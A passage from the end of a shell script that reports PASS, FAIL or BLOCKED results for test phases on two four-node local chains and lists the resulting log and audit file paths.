echo " Phase 2  chain A (4-node localnet)           : $([ $A_OK -eq 1 ] && echo PASS || echo FAIL)"
echo -n " Phase 2  chain B (4-node localnet)           : "
if [ "$B_OK" -eq 1 ]; then echo "PASS"
elif [ -f "$OUT/phase2-status.json" ]; then echo "BLOCKED"; cat "$OUT/phase2-status.json"
else echo "see logs"; fi
echo ""
echo "   $OUT/phase1.txt"
echo "   $OUT/chain-binding.txt   $OUT/signer-build.txt"
[ "$A_OK" -eq 1 ] && echo "   $OUT/chainA-PASS.txt"
[ "$B_OK" -eq 1 ] && echo "   $OUT/chainB-PASS.txt   $OUT/chainB-audit.json"
echo "=================================================================="
exit $P1
